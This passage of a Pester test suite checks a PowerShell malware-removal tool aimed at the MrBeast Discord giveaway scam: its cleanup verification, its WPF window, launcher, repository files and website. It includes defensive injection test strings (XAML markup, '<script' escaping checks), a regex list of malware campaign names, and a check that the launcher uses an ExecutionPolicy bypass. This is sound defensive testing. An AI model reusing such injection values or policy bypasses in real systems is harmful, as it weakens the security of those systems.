        $result.Remaining[0].Target | Should -Be 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
    }

    It 'stays clean when only a non-removable high finding remains' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyManualHigh')

        $result.Ran | Should -BeTrue
        $result.Clean | Should -BeTrue
        $result.High | Should -Be 1
        $result.Remaining.Count | Should -Be 0
    }

    It 'marks the pass incomplete when a check throws' {
        $result = Invoke-CleanupVerification -Checks @('Test-VerifyBroken')

        $result.Ran | Should -BeFalse
        $result.Clean | Should -BeFalse
        $result.Error | Should -Match 'boom'
        $result.Remaining.Count | Should -Be 0
    }

    It 'does not claim success when no named check ran' {
        $result = Invoke-CleanupVerification -Checks @('Test-DoesNotExist')

        $result.Ran | Should -BeFalse
        $result.Clean | Should -BeFalse
        $result.Checks | Should -Be 0
    }

    It 'includes the new removal checks in the verification pass' {
        $script:VerificationChecks.Count | Should -Be 28
        $script:VerificationChecks | Should -Contain 'Test-AfterTheft'
        $script:VerificationChecks | Should -Contain 'Test-GameLoader'
        $script:VerificationChecks | Should -Contain 'Test-SecuritySettings'
        $script:VerificationChecks | Should -Contain 'Test-RunMru'
        $script:VerificationChecks | Should -Contain 'Test-WalletApps'
        $script:VerificationChecks | Should -Contain 'Test-EditorExtensions'
        $script:VerificationChecks | Should -Contain 'Test-JavaSideload'
        $script:VerificationChecks | Should -Contain 'Test-ClipboardLure'
        $script:VerificationChecks | Should -Contain 'Test-BrowserHijack'
    }

    It 'writes a clean verification into the JSON and HTML reports' {
        $script:QuarantineRoot = Join-Path $TestDrive ('verify-clean-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions = New-Object System.Collections.Generic.List[object]
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-16T12:00:00'; Rule = 'LOADER-SCRIPT'; Severity = 'High'; Kind = 'File'
            Original = 'C:\Temp\S836.ps1'; Backup = 'C:\Q\S836.ps1.quarantine'; Sha256 = 'ABC'
            Result = 'quarantined'; Note = ''
        })
        $script:Verification = Invoke-CleanupVerification -Checks @('Test-VerifyNothing')

        Write-Report

        $json = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.json') -Raw | ConvertFrom-Json
        $json.verification.ran | Should -BeTrue
        $json.verification.clean | Should -BeTrue
        $json.verification.checks | Should -Be 1
        $json.verification.high_remaining | Should -Be 0
        @($json.verification.remaining).Count | Should -Be 0

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Cleanup verification'
        $html | Should -Match 'Verified clean'
        $html | Should -Match 'Re-checked 1 removal checks after quarantine\.'
        $html | Should -Match 'No high-severity finding remains\.'
        $html | Should -Not -Match 'Still present'
        $html | Should -Not -Match '<script'
    }

    It 'lists still-present items in the reports and escapes them' {
        $script:QuarantineRoot = Join-Path $TestDrive ('verify-left-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions = New-Object System.Collections.Generic.List[object]
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-16T12:00:00'; Rule = 'LOADER-SCRIPT'; Severity = 'High'; Kind = 'File'
            Original = 'C:\Temp\S836.ps1'; Backup = ''; Sha256 = ''
            Result = 'failed'; Note = 'file in use'
        })
        $script:Verification = Invoke-CleanupVerification -Checks @('Test-VerifyLeftover')

        Write-Report

        $json = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.json') -Raw | ConvertFrom-Json
        $json.verification.clean | Should -BeFalse
        $json.verification.high_remaining | Should -Be 1
        @($json.verification.remaining).Count | Should -Be 1
        @($json.verification.remaining)[0].rule | Should -Be 'LOADER-SCRIPT'
        @($json.verification.remaining)[0].target | Should -Be 'C:\Users\Test\AppData\Local\Temp\S836.ps1'

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Cleanup verification'
        $html | Should -Match 'Still present'
        $html | Should -Match '1 item\(s\) can still be removed\.'
        $html | Should -Match 'Leftover &lt;script&gt; &amp; sample'
        $html | Should -Match 'C:\\Users\\Test\\AppData\\Local\\Temp\\S836\.ps1'
        $html | Should -Not -Match '<script'
    }

    It 'shows a manual-review note when only non-removable high findings remain' {
        $script:QuarantineRoot = Join-Path $TestDrive ('verify-manual-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions = New-Object System.Collections.Generic.List[object]
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-16T12:00:00'; Rule = 'LOADER-SCRIPT'; Severity = 'High'; Kind = 'File'
            Original = 'C:\Temp\S836.ps1'; Backup = 'C:\Q\S836.ps1.quarantine'; Sha256 = 'ABC'
            Result = 'quarantined'; Note = ''
        })
        $script:Verification = Invoke-CleanupVerification -Checks @('Test-VerifyManualHigh')

        Write-Report

        $json = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.json') -Raw | ConvertFrom-Json
        $json.verification.clean | Should -BeTrue
        $json.verification.high_remaining | Should -Be 1

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Cleanup complete'
        $html | Should -Match 'no safe automatic fix\.'
        $html | Should -Not -Match 'Still present'
    }
}

Describe 'The window' {

    BeforeAll {
        [void](Test-WindowSupport)

        function New-WindowFinding {
            param([string]$Title, [string]$Tier = '', [string]$Severity = 'High', [string]$Action = 'Quarantine')
            [pscustomobject]@{
                Rule = 'TEST'; Severity = $Severity; Category = 'File'; Title = $Title; Target = ('C:\x\' + $Title); Detail = 'detail'; Evidence = ''; Sha256 = ''
                Removable = [bool]$Tier; Action = $Action; ActionLabel = 'move to quarantine'; Tier = $Tier; Data = @{}
            }
        }
        function New-TestLink {
            [hashtable]::Synchronized(@{
                Queue = New-Object 'System.Collections.Concurrent.ConcurrentQueue[object]'; Reply = New-Object Threading.AutoResetEvent $false
                Answer = 'N'; Findings = @(); Since = $null; Outcome = $null; Recovery = ''; Files = 0; Finished = ''
            })
        }
    }

    BeforeEach {
        $script:Ui           = New-TestLink
        $script:Findings     = New-Object System.Collections.Generic.List[object]
        $script:Actions      = New-Object System.Collections.Generic.List[object]
        $script:CheckBuffer  = New-Object System.Collections.Generic.List[object]
        $script:Targets      = @{}
        $script:Declined     = @{}
        $script:CheckOpen    = $false
        $script:SilentScan   = $false
        $script:SavedSteps   = $script:ScanSteps
    }

    AfterEach {
        if ($script:App -and $script:App.Window) { $script:App.Window.Close() }
        $script:App        = $null
        $script:Ui         = $null
        $script:CanPrompt  = $false
        $script:SilentScan = $false
        $script:ScanSteps  = $script:SavedSteps
    }

    It 'runs every check once and shows it under a known area' {
        $names = @($script:ScanSteps | ForEach-Object { $_[0] })
        $names.Count | Should -Be 34
        @($names | Sort-Object -Unique).Count | Should -Be 34
        # The question how it got in needs what the sweep finds.
        $names[-1] | Should -Be 'Test-Origin'
        $names[-2] | Should -Be 'Test-DeepSweep'
        $areas = @($script:AreaList | ForEach-Object { $_[0] })
        foreach ($step in $script:ScanSteps) {
            Get-Command -Name $step[0] -CommandType Function -ErrorAction SilentlyContinue | Should -Not -BeNullOrEmpty -Because "$($step[0]) must exist"
            $areas | Should -Contain $step[1]
            $step[2] | Should -BeGreaterThan 0
        }
        foreach ($check in $script:VerificationChecks) { $names | Should -Contain $check }
    }

    It 'has every part the code asks for' {
        ([xml]$script:WindowXaml).DocumentElement.LocalName | Should -Be 'Window'
        ([xml]$script:CardXaml).DocumentElement.LocalName | Should -Be 'Border'
        ([xml]$script:AreaXaml).DocumentElement.LocalName | Should -Be 'Border'
        $names = @([regex]::Matches($script:WindowXaml, 'x:Name="(\w+)"') | ForEach-Object { $_.Groups[1].Value })
        $region = [regex]::Match($content, '(?s)#region window\r?\n.+?#endregion').Value
        foreach ($match in [regex]::Matches($region, '(?:App\.Part|\$parts?)\.([A-Z]\w+)')) {
            if ($match.Groups[1].Value -in @('Visibility', 'BeginAnimation')) { continue }
            $names | Should -Contain $match.Groups[1].Value
        }
    }

    It 'never hides its own console' {
        $starter = [regex]::Match($content, '(?s)function Start-Elevated \{.+?\n\}').Value
        $starter | Should -Match "WindowStyle = 'Minimized'"
        $starter | Should -Not -Match 'Hidden'
    }

    It 'asks through the window and waits for the answer' {
        $script:CanPrompt = $true
        $script:Ui.Answer = 'Y'
        [void]$script:Ui.Reply.Set()
        Get-Answer 'Close Discord now?' 'N' | Should -Be 'Y'
        $message = $null
        $script:Ui.Queue.TryDequeue([ref]$message) | Should -BeTrue
        $message.Kind | Should -Be 'Ask'
        $message.Data.Question | Should -Be 'Close Discord now?'
    }

    It 'reports a scan as finished only when every check ran' {
        function Test-WindowOne { Add-Finding -Rule 'X' -Severity Info -Category File -Title 'one' -Target 'C:\one' }
        function Test-WindowTwo { throw 'boom' }
        $script:ScanSteps = @(, @('Test-WindowOne', 'Files', 1))
        Invoke-UiJob -Name 'Scan'
        $script:Ui.Finished | Should -Be 'Scan'
        $script:Ui.Findings.Count | Should -Be 1

        $script:Ui.Finished = ''
        $script:ScanSteps = @(@('Test-WindowOne', 'Files', 1), @('Test-WindowTwo', 'Files', 1))
        { Invoke-UiJob -Name 'Scan' } | Should -Throw
        $script:Ui.Finished | Should -Be ''
        $script:Ui.Findings.Count | Should -Be 0
    }

    It 'removes only what was ticked and remembers the rest' {
        foreach ($name in 'a', 'b', 'c') { $script:Findings.Add((New-WindowFinding $name 'Fix')) }
        Mock Invoke-Repair { [pscustomobject]@{ Handled = $Accepted.Count; Names = @($Accepted | ForEach-Object { $_.Title }) } }
        Invoke-UiJob -Name 'Repair' -Argument @(0, 2)
        $script:Ui.Outcome.Names | Should -Be @('a', 'c')
        $script:Declined.Count | Should -Be 1
        $script:Declined.ContainsKey((Get-FindingKey 'TEST' 'C:\x\b')) | Should -BeTrue

        { Invoke-UiJob -Name 'Repair' -Argument @() } | Should -Throw
    }

    It 'does not call an interrupted removal a success' {
        $script:Findings.Add((New-WindowFinding 'a' 'Fix'))
        Mock Invoke-Repair { }
        { Invoke-UiJob -Name 'Repair' -Argument @(0) } | Should -Throw
        $script:Ui.Finished | Should -Be ''
    }

    # The launcher always starts Windows PowerShell, so the window is tested there.
    Context 'screens' -Skip:($PSVersionTable.PSEdition -ne 'Desktop') {

        BeforeEach {
            [void](New-AppWindow)
        }

        It 'turns red, ticks the infection and leaves the rest to the user' {
            $script:Ui.Findings = @((New-WindowFinding 'bad' 'Fix'), (New-WindowFinding 'maybe' 'Review' 'Medium'), (New-WindowFinding 'trace' 'Trace' 'Low'), (New-WindowFinding 'note' '' 'Info'))
            Show-ScanResult
            $script:App.Part.ResultTitle.Text | Should -Be '1 threat found'
            $script:App.Part.ResultMain.Content | Should -Be 'Fix 2 items'
            $script:App.Cards.Count | Should -Be 3
            @($script:App.Cards | Where-Object { $_.IsChecked } | ForEach-Object { $_.Tag.Title }) | Should -Be @('bad', 'trace')
        }

        It 'cannot remove anything while nothing is ticked' {
            $script:Ui.Findings = @((New-WindowFinding 'maybe' 'Review' 'Medium'))
            Show-ScanResult
            $script:App.Part.ResultTitle.Text | Should -Be 'No sign of the scam'
            $script:App.Part.ResultMain.IsEnabled | Should -BeFalse
        }

        It 'says clean only without findings to act on' {
            $script:Ui.Findings = @((New-WindowFinding 'note' '' 'Info'))
            Show-ScanResult
            $script:App.Part.ResultTitle.Text | Should -Be 'This PC is clean'
            $script:Ui.Findings = @((New-WindowFinding 'stuck' '' 'High'))
            Show-ScanResult
            $script:App.Part.ResultTitle.Text | Should -Be '1 threat found'
        }

        It 'says when the malware got in' {
            $script:Ui.Since = [datetime]'2026-12-03T21:40:00'
            $script:Ui.Findings = @((New-WindowFinding 'bad' 'Fix'))
            Show-ScanResult
            $script:App.Part.ResultText.Text | Should -Match '^It got in on 3 December 2026\.'
        }

        It 'does not call a PC safe when Defender caught a stealer on it' {
            $caught = New-WindowFinding 'caught' '' 'Low'
            $caught.Rule = 'DEFENDER-HISTORY'
            $caught.Data = @{ When = [datetime]'2026-12-03T21:40:00'; Running = $false }
            $script:Ui.Findings = @($caught)
            Show-ScanResult
            $script:App.Part.ResultTitle.Text | Should -Be 'Clean now. And your accounts?'
            $script:App.Part.ResultMain.Content | Should -Be 'Save my account'

            $caught.Data.Running = $true
            Show-ScanResult
            $script:App.Part.ResultTitle.Text | Should -Be 'Save your accounts'
            $script:App.Part.ResultText.Text | Should -Match '3 December 2026'
            $script:App.Part.ResultMain.Content | Should -Be 'Save my account'

            $script:Ui.Findings = @($caught, (New-WindowFinding 'maybe' 'Review' 'Medium'))
            Show-ScanResult
            $script:App.Part.ResultTitle.Text | Should -Be 'Save your accounts'
            $script:App.Part.SaveAccount.Visibility | Should -Be 'Visible'
            $script:App.Part.ResultMain.IsEnabled | Should -BeFalse
        }

        It 'shows an error when a job stops halfway' {
            $script:App.JobName = 'Scan'
            $shell = [powershell]::Create()
            [void]$shell.AddScript('1')
            $script:App.Job = @{ Shell = $shell; Wait = $shell.BeginInvoke() }
            Complete-AppJob
            $script:App.Part.ResultTitle.Text | Should -Be 'That did not work'
        }

        It 'treats names from malware as plain text' {
            $name = '<Button Content="{x:Null}"/> & {Binding Path=x}'
            Add-AppCard -Title $name -Place $name -More $name
            $card = $script:App.Part.Cards.Children[0]
            $card.FindName('CardTitle').Text | Should -Be $name
            $card.FindName('CardMore').Text | Should -Be $name
        }

        It 'says what is left when the removal was not complete' {
            $script:Ui.Outcome = [pscustomobject]@{
                Handled = 1; Infected = $true; Clean = $false; High = 1; Checks = 26; Reinstall = $false; Wallet = $false; Folder = ''; Report = ''; Guide = ''; Lines = @()
                Remaining = @([pscustomobject]@{ Title = 'left'; Target = 'C:\left'; Detail = 'in use' })
            }
            Show-RepairResult
            $script:App.Part.ResultTitle.Text | Should -Be '1 item is still here'
            $script:App.Part.DeleteBackup.Visibility | Should -Be 'Visible'
        }

        It 'puts the focus on the safe answer' {
            Show-AppSheet -Title 'Delete the backup for good?' -Text 'x' -Accept 'Delete it' -Refuse 'Keep it' -OnYes { $script:Declined['yes'] = 1 }
            $script:App.Part.Sheet.Visibility | Should -Be 'Visible'
            $script:App.Part.SheetNo.Content | Should -Be 'Keep it'
            $script:App.OnNo | Should -BeNullOrEmpty
        }
    }
}

Describe 'Launcher' {

    It 'exists' {
        Test-Path -LiteralPath $launcher | Should -BeTrue
    }

    It 'starts the engine with a per-process execution policy bypass' {
        $launcherContent = Get-Content -LiteralPath $launcher -Raw
        $launcherContent | Should -Match 'ExecutionPolicy Bypass'
        $launcherContent | Should -Match 'MrBeast-Discord-Scam-Remover\.ps1'
    }

    It 'looks for the engine next to itself and under src' {
        $launcherContent = Get-Content -LiteralPath $launcher -Raw
        $launcherContent | Should -Match '%~dp0MrBeast-Discord-Scam-Remover\.ps1'
        $launcherContent | Should -Match '%~dp0src\\MrBeast-Discord-Scam-Remover\.ps1'
    }

    It 'does not forward command-line arguments' {
        $launcherContent = Get-Content -LiteralPath $launcher -Raw
        $launcherContent | Should -Not -Match '%\*'
        $launcherContent | Should -Not -Match '-Interactive'
    }

    It 'keeps CRLF line endings for cmd.exe' {
        $bytes = [IO.File]::ReadAllBytes($launcher)
        $crlf  = 0
        for ($i = 0; $i -lt $bytes.Length - 1; $i++) {
            if ($bytes[$i] -eq 13 -and $bytes[$i + 1] -eq 10) { $crlf++ }
        }
        $crlf | Should -BeGreaterThan 10
    }
}

Describe 'Repository files' {

    It 'has a valid IOC file with the author' {
        $json = Get-Content -LiteralPath (Join-Path $root 'iocs\mrbeast-discord-scam-iocs.json') -Raw | ConvertFrom-Json
        $json.hashes.Count | Should -BeGreaterThan 0
        $json.hashes[0].sha256.Length | Should -Be 64
        $json.author | Should -Be 'Pace1337'
    }

    It 'stays on the malware behind the MrBeast giveaway spam' {
        # Campaigns with no known link to the scam were removed in 3.2.0.
        $foreign = '(?i)kongtuke|suomirat|crashfix|terminalfix|mops stealer|revstealer|gta ?6|wln\.ink|pdfviewer|dutekbot|certenrollctrl'
        $files = @(Join-Path $root 'src\MrBeast-Discord-Scam-Remover.ps1'; $readme; Join-Path $root 'iocs\mrbeast-discord-scam-iocs.json')
        $files += @(Get-ChildItem -LiteralPath $docs, (Join-Path $root 'guides') -File -Recurse | Where-Object { $_.Extension -in '.html', '.md', '.txt', '.xml' } | ForEach-Object { $_.FullName })
        foreach ($file in $files) {
            [regex]::Match((Get-Content -LiteralPath $file -Raw), $foreign).Value | Should -Be '' -Because "$file is about the MrBeast scam"
        }
    }

    It 'has a build script' {
        Test-Path -LiteralPath (Join-Path $root 'tools\Build-Release.ps1') | Should -BeTrue
    }

    It 'puts the release files inside one top-level folder' {
        $build = Get-Content -LiteralPath (Join-Path $root 'tools\Build-Release.ps1') -Raw
        $build | Should -Match 'Compress-Archive -Path \$stage'
        $build | Should -Not -Match 'Join-Path \$stage ''\*'''
    }

    It 'does not ship a PNG image' {
        Test-Path -LiteralPath (Join-Path $root 'docs\og.png') | Should -BeFalse
        $readmeText = Get-Content -LiteralPath $readme -Raw
        $readmeText | Should -Not -Match '\.png'
        $indexContent = Get-Content -LiteralPath (Join-Path $root 'docs\index.html') -Raw
        $indexContent | Should -Not -Match 'og\.png'
    }

    It 'finds every picture the README shows' {
        $readmeText = Get-Content -LiteralPath $readme -Raw
        $pictures = @([regex]::Matches($readmeText, 'src="(docs/[^"]+)"') | ForEach-Object { $_.Groups[1].Value } | Sort-Object -Unique)
        $pictures.Count | Should -BeGreaterThan 3
        foreach ($picture in $pictures) { Test-Path -LiteralPath (Join-Path $root $picture) | Should -BeTrue -Because "the README shows $picture" }
    }

    It 'ships pictures that look the same on every computer' {
        foreach ($picture in Get-ChildItem -LiteralPath (Join-Path $root 'docs\img') -File) {
            $picture.Extension | Should -Be '.svg'
            $text = Get-Content -LiteralPath $picture.FullName -Raw -Encoding UTF8
            { [xml]$text } | Should -Not -Throw -Because "$($picture.Name) must be valid"
            $text | Should -Not -Match '<text|<script|<image|font-family' -Because "$($picture.Name) must not depend on fonts or other files"
            Test-Path -LiteralPath (Join-Path $root ('tools\artwork\' + $picture.Name)) | Should -BeTrue -Because "$($picture.Name) needs its source"
        }
    }

    It 'says the same version everywhere' {
        $version = $script:Version
        foreach ($place in @(
            @('tools\Build-Release.ps1', "Version = '$version'"),
            @('tools\Build-Release.ps1', "MrBeast Discord Scam Remover $version"),
            @('guides\MRBEAST-DISCORD-SCAM-REMOVAL.md', "Remover-$version.zip"),
            @('docs\index.html', "Version $version"),
            @('docs\index.html', "`"softwareVersion`": `"$version`""),
            @('docs\remove-mrbeast-discord-scam.html', "Remover-$version.zip"),
            @('docs\llms.txt', "Current version: $version"),
            @('CHANGELOG.md', "## $version - ")
        )) {
            $text = Get-Content -LiteralPath (Join-Path $root $place[0]) -Raw -Encoding UTF8
            $text.Contains($place[1]) | Should -BeTrue -Because "$($place[0]) must say $($place[1])"
        }
    }

    It 'does not show command-line switches in the README' {
        $readmeContent = Get-Content -LiteralPath $readme -Raw
        $readmeContent | Should -Not -Match 'MrBeast-Discord-Scam-Remover\.cmd\s+-'
        $readmeContent | Should -Match 'Pace1337'
    }

    It 'surfaces the changelog in the README and release notes' {
        $readmeContent = Get-Content -LiteralPath $readme -Raw
        $readmeContent | Should -Match '\[Changelog\]\(CHANGELOG\.md\)'
        $releaseWorkflow = Get-Content -LiteralPath (Join-Path $root '.github\workflows\release.yml') -Raw
        $releaseWorkflow | Should -Match 'CHANGELOG\.md'
        $releaseWorkflow | Should -Match 'body_path: \$\{\{ runner\.temp \}\}/release-notes\.md'
        $releaseWorkflow | Should -Not -Match 'generate_release_notes'
    }
}

Describe 'Website' {

    It 'lists every public page in the sitemap' {
        $sitemap = Get-Content -LiteralPath (Join-Path $docs 'sitemap.xml') -Raw
        foreach ($page in Get-ChildItem -LiteralPath $docs -Filter *.html) {
            $loc = if ($page.Name -eq 'index.html') {
                'https://pace1337.github.io/MrBeast-Discord-Scam-Remover/'
            } else {
                'https://pace1337.github.io/MrBeast-Discord-Scam-Remover/' + $page.Name
            }
            $sitemap | Should -Match ([regex]::Escape($loc)) -Because "$($page.Name) should be indexable"
        }
    }

    It 'gives every page a canonical URL' {
        foreach ($page in Get-ChildItem -LiteralPath $docs -Filter *.html) {
            $text = Get-Content -LiteralPath $page.FullName -Raw
            $text | Should -Match '<link rel="canonical" href="https://pace1337\.github\.io/MrBeast-Discord-Scam-Remover/' -Because "$($page.Name) needs a canonical URL"
        }
    }

    It 'has no broken local links' {
        foreach ($page in Get-ChildItem -LiteralPath $docs -Filter *.html) {
            $text = Get-Content -LiteralPath $page.FullName -Raw
            foreach ($match in [regex]::Matches($text, '(?:href|src)="([^"#]+)"')) {
                $href = $match.Groups[1].Value
                if ($href -match '^(https?:|mailto:)') { continue }
                Test-Path -LiteralPath (Join-Path $docs $href) | Should -BeTrue -Because "$($page.Name) links to $href"
            }
        }
    }

    It 'tells every story on one page only' {
        # Google crawled the site in December 2026 and left it out of the index.
        # Half of the text was on two or three pages at once.
        Get-ChildItem -LiteralPath $docs -Filter *.md | Should -BeNullOrEmpty -Because 'the site has one version of each page'

        $pages = [ordered]@{}
        foreach ($page in Get-ChildItem -LiteralPath $docs -Filter *.html) {
            $text = Get-Content -LiteralPath $page.FullName -Raw -Encoding UTF8
            $text = $text -replace '(?s)<(script|head|header|footer)\b.*?</\1>', ' ' -replace '<[^>]+>', ' '
            $words = @([regex]::Matches($text.ToLowerInvariant(), '[a-z0-9]+') | ForEach-Object { $_.Value })
            $set = New-Object 'System.Collections.Generic.HashSet[string]'
            for ($i = 0; $i -le $words.Count - 7; $i++) { [void]$set.Add($words[$i..($i + 6)] -join ' ') }
            $pages[$page.Name] = $set
        }
        $names = @($pages.Keys)
        for ($a = 0; $a -lt $names.Count; $a++) {
            for ($b = $a + 1; $b -lt $names.Count; $b++) {
                $shared = New-Object 'System.Collections.Generic.HashSet[string]' (, [string[]]@($pages[$names[$a]]))
                $shared.IntersectWith($pages[$names[$b]])
                $share = $shared.Count / [Math]::Max(1, [Math]::Min($pages[$names[$a]].Count, $pages[$names[$b]].Count))
                $share | Should -BeLessThan 0.12 -Because "$($names[$a]) and $($names[$b]) must not repeat each other"
            }
        }
    }

    It 'supports IndexNow with a matching key file' {
        $keyFile = Get-ChildItem -LiteralPath $docs -Filter '*.txt' |
            Where-Object { $_.BaseName -match '^[0-9a-f]{32}$' } |
            Select-Object -First 1
        $keyFile | Should -Not -BeNullOrEmpty
        (Get-Content -LiteralPath $keyFile.FullName -Raw).Trim() | Should -Be $keyFile.BaseName
    }

    It 'has an llms.txt summary that credits Pace1337' {
        $llms = Get-Content -LiteralPath (Join-Path $docs 'llms.txt') -Raw
        $llms | Should -Match 'Pace1337'
        $llms | Should -Match 'MrBeast Discord'
    }
}
